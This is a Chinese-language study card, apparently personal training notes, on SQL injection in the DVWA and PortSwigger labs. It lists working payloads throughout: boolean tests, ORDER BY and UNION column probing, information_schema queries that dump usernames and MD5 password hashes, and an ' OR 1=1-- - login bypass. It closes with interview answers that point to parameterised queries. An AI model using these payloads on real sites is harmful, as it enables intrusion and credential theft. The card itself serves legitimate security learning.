# 漏洞原理卡：SQL 注入（信息收集 → UNION → 绕过）

> 建立日期 2026-12-16　｜　场景：DVWA Low/sqIli、PortSwigger Lab 1–2
> 一句话：**用户输入被当成 SQL 代码拼接执行，于是可以改写原有查询的语义。**

---

## 一、怎么判断"有注入"

| 现象 | 含义 |
|---|---|
| 输入 `1` → 正常显示数据 | 基线 |
| 输入 `1'` → 整页空白（HTTP 500） | 语法错误，语句没执行（`low.php` 的 `or die` 被 PHP 8 异常绕过，报错被吞） |
| 输入 `1' and '1'='1` → 正常、有结果 | 恒真，条件成立 |
| 输入 `1' and '1'='2` → **页面正常、没有结果行** | 恒假，语句执行了、0 行 |

**证据 = 两次响应能区分**，不是"页面出现报错"。

- 有回显的地方：用 `1=1 / 1=2` 两次对比
- 没有回显的地方（登录页只有成功/失败）：直接试恒真绕过，或时间盲测

---

## 二、引号与注释（最容易错的地方）

模板：`... WHERE user_id = '$id';`

| 输入 | 拼出来的结果 |
|---|---|
| `1' and 1=1` | `'1' and 1=1'` → 末尾多一个引号 → 语法错 → 500 空白 |
| `1' and '1'='1` | `'1' and '1'='1'` → 合法，恒真 ✅ |
| `1' and 1=1-- -` | `'1' and 1=1-- -';` → `-- ` 在字符串外，把尾部注释掉 ✅ |
| `1' and '1'='2-- -` | `'1' and '1'='2-- -';` → `'2-- -'` 是被引号包住的字符串，**`--` 不是注释** → 0 行 |

**规则：`--` 必须跟一个空白字符；而且必须在字符串外才生效。** 在引号里面 `--`、`#`、`/*` 只是普通字符。

---

## 三、`AND 1=1` vs `OR 1=1`

```
A AND 1=1  ≡  A        ← 什么都没改变
A OR  1=1  ≡  永远为真   ← 所有行都满足
```

- **绕过（看到全部）** → `' OR 1=1-- -`
- **加判断（布尔盲注）** → `AND '1'='1' / AND '1'='2'`

---

## 四、判列数 → 回显位 → 查数据

```sql
-- 1. 列数：order by 1/2/3… 到空白为止（空白前一个数字 = 列数）
1' order by 2-- -       -- 正常
1' order by 3-- -       -- 空白 → 只有 2 列

-- 2. 另一种判列数：union select NULL 递增到不报错
1' union select NULL,NULL-- -

-- 3. 找回显位
1' union select 1,2-- -    → 页面出现 1 和 2 的位置
```

`UNION` 前提：**两边列数相同、类型兼容**。

从 `information_schema` 查元数据（只查当前库要加 `table_schema=database()`）：

```sql
-- 库名 / 版本
1' union select 1,database()-- -
1' union select 1,@@version-- -

-- 表名
1' union select 1,group_concat(table_name) from information_schema.tables where table_schema=database()-- -

-- 列名（必须同时限库和表，否则会混进其他库同名 users 的列：USER、PASSWORD_ERRORS、PASSWORD_EXPIRATION_TIME）
1' union select 1,group_concat(column_name) from information_schema.columns
   where table_schema=database() and table_name='users'-- -

-- 数据：0x3a = 冒号，用来当分隔符免写引号
1' union select 1,group_concat(user,0x3a,password) from users-- -
```

`group_concat`：把多行拼成一个字符串（默认逗号分隔），**不是排序**。不加它时 `union` 返回多行，能逐行显示的界面看得到全部，只显示一行的界面就只能看到第一条。

DVWA 五个账号（MD5 无盐，`5f4dcc3b5aa765d61d8327deb882cf99` = `password`）：

```
admin:5f4dcc3b...   gordonb:e99a18c4...   1337:8d3533d7...
pablo:0d107d09...   smithy:5f4dcc3b...
```

**admin 和 smithy 哈希相同** → 同密码同哈希（无盐 MD5 可查表还原）。加盐后同密码也会不同。

---

## 五、PortSwigger Lab 1 / Lab 2 对照

| | Lab 1 检索隐藏数据 | Lab 2 登录绕过 |
|---|---|---|
| 注入点 | URL 的 `category` 参数 | 登录页 `username` 字段 |
| 原 SQL | `... WHERE category = 'Gifts' AND released = 1` | `... WHERE username = '$u' AND password = '$p'` |
| payload | `' OR 1=1-- -` | `' OR 1=1-- -`（密码随便） |
| 原理 | `OR 1=1` 恒真 + 注释掉 `AND released = 1` | `OR 1=1` 恒真 + 注释掉 `AND password = '...'` |
| 卡点 | 用 `AND 1=1` 没效果；只去掉 released 不放 category 也没效果 | 布尔对比不生效（无回显）；已登录时 `/login` 被 302，payload 没发出去 → 先登出 |

---

## 六、面试三层追问

1. **Q：为什么一个单引号就能改变 SQL 的语义？**
   A：因为代码是字符串拼接，输入里的 `'` 提前闭合了字面量，后面的内容被当成 SQL 代码解析。
2. **Q：过滤单引号为什么防不住？**
   A：根本原因是"拼接"而不是某个字符：数字型注入、双引号/括号包裹、`LIKE`、二次注入、宽字节都能绕过；正解是参数化查询/预编译。
3. **Q：`OR 1=1` 能做什么、不能做什么？**
   A：只做"让 WHERE 恒真"→ 绕过过滤/登录；要取出本来不回显的数据需要 `UNION`（列数相同、类型兼容、有回显位）或盲注（布尔/时间/带外）。
